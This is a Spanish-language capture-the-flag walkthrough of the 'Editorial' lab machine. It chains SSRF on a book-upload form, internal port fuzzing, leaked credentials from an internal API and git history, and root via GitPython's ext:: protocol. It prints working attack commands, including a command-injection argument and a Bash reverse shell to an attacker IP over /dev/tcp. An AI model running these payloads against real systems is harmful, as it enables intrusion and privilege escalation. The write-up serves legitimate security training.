**Sistema operativo:** Linux  
**Dificultad:** Easy

## 1. Reconocimiento

### 1.1. Enumeración de puertos

Comenzamos realizando un escaneo de puertos con RustScan para identificar los servicios disponibles en la máquina objetivo.

```
# rustscan para escanear los puertos del objetivo
rustscan -a $target --ulimit 5000 -g > scan.txt

# guardamos la salida en la variable ports
set ports (grep -oP '\[\K[^\]]+' scan.txt)
```

Una vez identificados los puertos, utilizamos Nmap para obtener información más detallada sobre los servicios y sus versiones.

```
nmap -p$ports -sSVC -oN scan2.txt $target -vvv
```

Salida:

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.9p1 Ubuntu 3ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0d:ed:b2:9c:e2:53:fb:d4:c8:c1:19:6e:75:80:d8:64 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBMApl7gtas1JLYVJ1BwP3Kpc6oXk6sp2JyCHM37ULGN+DRZ4kw2BBqO/yozkui+j1Yma1wnYsxv0oVYhjGeJavM=
|   256 0f:b9:a7:51:0e:00:d5:7b:5b:7c:5f:bf:2b:ed:53:a0 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMXtxiT4ZZTGZX4222Zer7f/kAWwdCWM/rGzRrGVZhYx
80/tcp open  http    syn-ack ttl 63 nginx 1.18.0 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://editorial.htb
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Observamos que la máquina tiene un dominio asociado: `editorial.htb`. Para poder acceder correctamente al sitio web, lo agregamos a nuestro archivo `/etc/hosts`.

```
echo '10.129.161.210 editorial.htb' | sudo tee -a /etc/hosts
10.129.161.210 editorial.htb
```

### 1.2. Enumeración de servicios

Continuamos identificando las tecnologías utilizadas por el servidor web mediante WhatWeb.

```
 whatweb http://editorial.htb
http://editorial.htb [200 OK] Bootstrap, Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][nginx/1.18.0 (Ubuntu)], IP[10.129.161.210], Title[Editorial Tiempo Arriba], X-UA-Compatible[IE=edge], nginx[1.18.0]
```

No encontramos información que indicara directamente una versión vulnerable de las tecnologías identificadas, por lo que continuamos con la enumeración del contenido web.

#### 1.2.1. Fuzzing web

Utilizamos FFUF para descubrir directorios y recursos disponibles en el servidor.

```
ffuf -c -ic -u http://editorial.htb/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt 

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/   \/_/       

       v2.1.0
________________________________________________

 :: Method           : GET
 :: URL              : http://editorial.htb/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

upload                  [Status: 200, Size: 7140, Words: 1952, Lines: 210, Duration: 123ms]
about                   [Status: 200, Size: 2939, Words: 492, Lines: 72, Duration: 191ms]
```

Al revisar el directorio `upload`, encontramos una página que permite subir un libro a la editorial. Decidimos interceptar la solicitud con Burp Suite para analizar los parámetros que recibe el servidor.

<img src="/budahacksecurity/uploads/md_images/editorial/editorial-1.png" style="max-width:100%; border-radius:8px;">

Algo que llamó nuestra atención fue que el formulario permitía introducir una URL relacionada con la información del libro.

Esto nos hizo sospechar que el servidor podría estar realizando solicitudes HTTP a direcciones proporcionadas por el usuario. Por esa razón, decidimos comprobar si existía una vulnerabilidad SSRF.


## 2. Explotación

### 2.1. Identificación de SSRF

SSRF (_Server-Side Request Forgery_) es una vulnerabilidad que permite provocar que una aplicación realice solicitudes desde el propio servidor hacia una dirección indicada por el usuario.

Esto puede ser peligroso porque el servidor podría tener acceso a recursos internos que no están disponibles desde el exterior.

Para comprobar esta posibilidad, levantamos un servidor HTTP local en nuestra máquina atacante.

```
python -m http.server 80
```

Después, enviamos una solicitud desde el formulario indicando una URL que apunta a nuestro servidor.

Al recibir la solicitud, observamos una conexión entrante procedente de la dirección IP de la máquina objetivo.

```
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.129.161.210 - - [27/Dec/2026 16:13:09] code 404, message File not found
10.129.161.210 - - [27/Dec/2026 16:13:09] "GET /book.php HTTP/1.1" 404 -
```

Aunque el servidor respondió con un error 404, esto no significa que la prueba haya fallado. Lo importante es que recibimos una conexión desde la máquina objetivo.

Con esto confirmamos que el backend realiza solicitudes HTTP utilizando la URL que proporcionamos en el formulario. Por lo tanto, identificamos una vulnerabilidad SSRF.

### 2.2. Enumeración de puertos internos

Una vez confirmada la SSRF, decidimos utilizarla para investigar los servicios que podrían estar escuchando localmente en la máquina.

Primero generamos una lista de puertos para realizar la enumeración.

```
seq 1 10000 > ports.txt
```

A continuación, capturamos la solicitud del formulario con Burp Suite y la modificamos para que el parámetro `bookurl` apuntara a `127.0.0.1`, utilizando `FUZZ` como marcador del puerto que queremos probar.

```
POST /upload-cover HTTP/1.1
Host: editorial.htb
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryJTNAQpf0YmaJcCfP
Connection: close

------WebKitFormBoundaryJTNAQpf0YmaJcCfP
Content-Disposition: form-data; name="bookurl"

http://127.0.0.1:FUZZ
------WebKitFormBoundaryJTNAQpf0YmaJcCfP
Content-Disposition: form-data; name="bookfile"; filename=""
Content-Type: application/octet-stream


------WebKitFormBoundaryJTNAQpf0YmaJcCfP--
```

Después ejecutamos FFUF utilizando la solicitud guardada para probar los diferentes puertos internos.

```
ffuf -c -ic -request req.txt   -request-proto http -w ports.txt  -mc all -fs 61

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/  \/___/    \/_/       

       v2.1.0
________________________________________________

 :: Method           : POST
 :: URL              : http://editorial.htb/upload-cover
 :: Wordlist         : FUZZ: /home/bda/Desktop/htb/linux/easy/editorial/ports.txt
 :: Header           : Host: editorial.htb
 :: Header           : Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryJTNAQpf0YmaJcCfP
 :: Header           : Connection: close
 :: Data             : ------WebKitFormBoundaryJTNAQpf0YmaJcCfP
Content-Disposition: form-data; name="bookurl"

http://127.0.0.1:FUZZ
------WebKitFormBoundaryJTNAQpf0YmaJcCfP
Content-Disposition: form-data; name="bookfile"; filename=""
Content-Type: application/octet-stream


------WebKitFormBoundaryJTNAQpf0YmaJcCfP--
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: all
 :: Filter           : Response size: 61
________________________________________________

5000                    [Status: 200, Size: 51, Words: 1, Lines: 1, Duration: 323ms]
```

Encontramos una respuesta diferente en el puerto `5000`. Esto nos indicó que probablemente existía un servicio interno escuchando en ese puerto.

### 2.3. Enumeración de la API interna

Utilizando la SSRF, accedimos al servicio interno del puerto 5000 mediante el formulario de subida.

Al revisar las respuestas de la aplicación, encontramos una API interna que exponía información sobre diferentes rutas y recursos de la plataforma.

<img src="/budahacksecurity/uploads/md_images/editorial/editorial-2.png" style="max-width:100%; border-radius:8px;">

Entre los recursos disponibles, nos llamó la atención el endpoint relacionado con los mensajes destinados a los nuevos autores.

Al solicitar la información de los autores, encontramos un mensaje que contenía credenciales de acceso.

<img src="/budahacksecurity/uploads/md_images/editorial/editorial-3.png" style="max-width:100%; border-radius:8px;">

Estas credenciales correspondían al usuario `dev`.

Con la información obtenida, conseguimos conectarnos mediante SSH y acceder al sistema como dicho usuario.


## 3. Post-explotación

### 3.1. Enumeración de usuarios

Una vez dentro de la máquina como `dev`, comenzamos a enumerar el sistema para identificar otros usuarios y posibles rutas para escalar privilegios.

Ejecutamos el siguiente comando para mostrar los usuarios que tienen asignada una shell Bash:

```
dev@editorial:~$ cat /etc/passwd | grep /bin/bash | cut -d ":" -f1
root
prod
dev
```

Encontramos tres usuarios relevantes: `root`, `prod` y `dev`.

El usuario `prod` llamó nuestra atención porque todavía no teníamos acceso a su cuenta. Decidimos continuar investigando los archivos y directorios disponibles.

### 3.2. Enumeración del historial de Git

Durante la enumeración encontramos un repositorio Git dentro del directorio de la aplicación:

```
/home/dev/apps/.git
```

Los repositorios Git almacenan el historial de cambios del proyecto. Esto significa que, aunque un desarrollador elimine información sensible del código actual, esa información podría seguir disponible en versiones anteriores.

Decidimos revisar el historial de commits para investigar los cambios realizados en la aplicación.

```
git log
WARNING: terminal is not fully functional
Press RETURN to continue 
commit 8ad0f3187e2bda88bba85074635ea942974587e8 (HEAD -> master)
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 21:04:21 2023 -0500

    fix: bugfix in api port endpoint

commit dfef9f20e57d730b7d71967582035925d57ad883
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 21:01:11 2023 -0500

    change: remove debug and update api port

commit b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 20:55:08 2023 -0500

    change(api): downgrading prod to dev
    
    * To use development environment.

commit 1e84a036b2f33c59e2390730699a488c65643d28
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 20:51:10 2023 -0500

    feat: create api to editorial info
    
    * It (will) contains internal info about the editorial, this enable
       faster access to information.

commit 3251ec9e8ffdd9b938e83e3b9fbf5fd1efa9bbb8
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 20:48:43 2023 -0500

    feat: create editorial app
    
    * This contains the base of this project.
    * Also we add a feature to enable to external authors send us their
       books and validate a future post in our editorial.
```

Uno de los commits que más llamó nuestra atención fue `b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae`, cuya descripción indicaba que se había cambiado la configuración de producción a desarrollo.

Esto nos hizo sospechar que durante ese cambio podrían haberse modificado datos sensibles, como las credenciales de algún usuario.

Para comprobarlo, revisamos los cambios introducidos en ese commit.

```
dev@editorial:~/apps/.git$ git show b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae
WARNING: terminal is not fully functional
Press RETURN to continue 
commit b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 20:55:08 2023 -0500

    change(api): downgrading prod to dev
    
    * To use development environment.

diff --git a/app_api/app.py b/app_api/app.py
index 61b786f..3373b14 100644
--- a/app_api/app.py
+++ b/app_api/app.py
@@ -64,7 +64,7 @@ def index():
 @app.route(api_route + '/authors/message', methods=['GET'])
 def api_mail_new_authors():
     return jsonify({
-        'template_mail_message': "Welcome to the team! We are thrilled to have you on board and can't wait to see the incredible content you'll bring to the table.\n\nYour login credentials for our in
ternal forum and authors site are:\nUsername: prod\nPassword: 080217_Producti0n_2023!@\nPlease be sure to change your password as soon as possible for security purposes.\n\nDon't hesitate to reach out 
if you have any questions or ideas - we're always here to support you.\n\nBest regards, " + api_editorial_name + " Team."
+        'template_mail_message': "Welcome to the team! We are thrilled to have you on board and can't wait to see the incredible content you'll bring to the table.\n\nYour login credentials for our in
ternal forum and authors site are:\nUsername: dev\nPassword: dev080217_devAPI!@\nPlease be sure to change your password as soon as possible for security purposes.\n\nDon't hesitate to reach out if you 
have any questions or ideas - we're always here to support you.\n\nBest regards, " + api_editorial_name + " Team."
     }) # TODO: replace dev credentials when checks pass
 
 # -------------------------------
```

Al revisar el cambio, encontramos que anteriormente el mensaje contenía credenciales del usuario `prod`. Aunque posteriormente fueron reemplazadas por las credenciales de `dev`, el valor anterior seguía almacenado en el historial de Git.

De esta manera recuperamos la contraseña del usuario `prod`:

```
Username: prod
Password: 080217_Producti0n_2023!@
```

Este hallazgo nos permitió pasar de `dev` a `prod`.

### 3.3. Acceso al usuario prod

Utilizamos las credenciales encontradas para cambiar al usuario `prod`.

```
su prod
password: ********
```

Una vez dentro, continuamos enumerando los permisos que tenía esta cuenta para identificar posibles oportunidades de escalada de privilegios.


### 3.4. Escalada de privilegios: de prod a root

El siguiente paso fue comprobar qué comandos podía ejecutar el usuario `prod` con privilegios administrativos.

Para ello utilizamos:

```
sudo -l
```

Encontramos que el usuario `prod` tenía permiso para ejecutar un script de Python como `root`:

```
(root) /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py *
```

Esto significa que podemos ejecutar ese programa con privilegios de administrador y, además, proporcionarle argumentos.

Decidimos analizar el script para entender qué hacía y si alguno de sus parámetros podía ser controlado por nosotros.

El archivo se encuentra en:

```
/opt/internal_apps/clone_changes/clone_prod_change.py
```

El script utiliza GitPython para clonar un repositorio. Lo importante es que recibe la URL del repositorio como argumento y posteriormente la entrega al método `clone_from()`.

Además, encontramos que la clonación habilita explícitamente la siguiente opción:

```
protocol.ext.allow=always
```

Esta configuración es especialmente importante porque permite utilizar el protocolo `ext::` de Git.

Normalmente, Git utiliza protocolos como HTTP, HTTPS o SSH para comunicarse con repositorios remotos. Sin embargo, `ext::` permite ejecutar un programa externo como mecanismo de transporte.

El problema de seguridad aparece porque se cumplen tres condiciones:

1. Podemos controlar la URL que recibe el script.
    
2. El script permite utilizar el protocolo externo `ext::`.
    
3. El programa se ejecuta como `root` mediante `sudo`.


Por tanto, podemos proporcionar una URL especialmente construida para conseguir que Git ejecute un comando externo.

Como el proceso se ejecuta con privilegios de administrador, el comando también se ejecutará con esos privilegios.

#### Explotación

Para comprobar que podíamos ejecutar comandos como `root`, utilizamos el siguiente comando:

```
prod@editorial:~$ sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c id% >% /tmp/ext-proof'
```

El comando utiliza `ext::` para indicar a Git que debe ejecutar un programa externo.

La parte `sh -c` permite ejecutar una instrucción mediante una shell. Por su parte, `%` representa un espacio literal dentro de los argumentos del protocolo `git-remote-ext`.

En este caso, ejecutamos `id` y redirigimos su resultado hacia `/tmp/ext-proof`.

Aunque Git puede terminar mostrando un error al intentar completar la clonación, eso no significa que el comando no se haya ejecutado. El comando externo se inicia antes de que Git compruebe si el proceso remoto responde correctamente al protocolo Git.

Al revisar el archivo generado, encontramos:

```
uid=0(root) gid=0(root) groups=0(root)
```

Esto confirmó que habíamos conseguido ejecutar comandos con los privilegios de `root`.

El mecanismo utilizado corresponde a la ejecución de comandos mediante el protocolo externo de Git, asociado en este escenario a la vulnerabilidad CVE-2022-24439 de GitPython.

#### Obtención de una shell de root

Después de comprobar que podíamos ejecutar comandos como administrador, el siguiente objetivo fue obtener una shell interactiva.

Para ello preparamos un listener en nuestra máquina atacante y utilizamos el siguiente comando desde la sesión de `prod`:

```
prod@editorial:~$ sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::bash -c bash% -i% >&% /dev/tcp/10.10.17.211/4444% 0>&1'
```

El objetivo es que Bash establezca una conexión hacia nuestra máquina atacante y redirija su entrada y salida a través de ella.

De esta manera, podemos interactuar con la terminal remota desde nuestro equipo.

<img src="/budahacksecurity/uploads/md_images/editorial/editorial-4.png" style="max-width:100%; border-radius:8px;">
